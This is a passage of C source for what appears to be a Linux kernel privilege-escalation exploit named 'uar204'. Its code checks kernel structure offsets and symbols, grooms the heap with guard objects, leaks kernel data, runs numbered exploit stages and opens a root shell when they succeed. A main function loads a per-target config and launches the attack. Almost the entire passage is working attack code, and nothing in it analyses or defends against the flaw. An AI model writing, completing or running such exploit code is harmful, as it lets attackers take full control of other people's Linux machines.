	    !UAR_STOCK_ROOT_USER || !UAR_STOCK_INIT_USER_NS ||
	    !UAR_STOCK_INIT_UCOUNTS || !UAR_STOCK_INIT_GROUPS ||
	    !UAR_STOCK_SECURITY || !UAR_FAKE_OBJECT_OFFSET ||
	    !UAR_OFF_SKB_DESTRUCTOR || !UAR_OFF_CRED_SECURITY)
		return 10;
	if (uar_build_filter(program, UAR_X_DIVS))
		return 1;
	if (uar_create_queues())
		return 1;
	if (uar_leak_pipeline(program)) {
		uar_destroy_queues();
		return 2;
	}
	guards = calloc(UAR_GUARD_COUNT, sizeof(*guards));
	if (!guards) {
		uar_destroy_queues();
		return 1;
	}
	guard_count = uar_make_guards(guards, UAR_GUARD_COUNT);
	if (guard_count < UAR_FIRST_DRAIN_COUNT) {
		free(guards);
		uar_destroy_queues();
		return 3;
	}
	{
		unsigned int i;

		for (i = 0; i < guard_count; i++)
			uar_arm_guard(&guards[i]);
	}
	for (stage = 0; stage < UAR_FINAL_STAGES; stage++) {
		if (uar_exploit_stage(program, stage, guards, guard_count))
			continue;
		if (uar_finish_root())
			uar_root_shell();
	}
	{
		unsigned int i;

		for (i = 0; i < guard_count; i++)
			uar_close_pair(&guards[i]);
	}
	free(guards);
	uar_destroy_queues();
	return 4;
}

int main(int argc, char **argv)
{
	int r;
	const char *config = NULL;
	int argi;

	for (argi = 1; argi < argc; argi++) {
		if (!strcmp(argv[argi], "--config") && argi + 1 < argc)
			config = argv[++argi];
	}
	if (uar204_config_load(config)) {
		fprintf(stderr, "uar204: no target config (use --config <file> or UAR204_CONFIG)\n");
		return 10;
	}
	if (uar204_layout_validate()) {
		fprintf(stderr, "uar204: target layout is incomplete or inconsistent\n");
		return 10;
	}
	setvbuf(stdout, NULL, _IONBF, 0);
	if (getuid() == 0)
		uar_root_shell();
	if (readlink("/proc/self/exe", uar_self_path,
		     sizeof(uar_self_path) - 1) <= 0)
		return 1;
	uar_pin(0);
	r = uar_exploit();
	return r;
}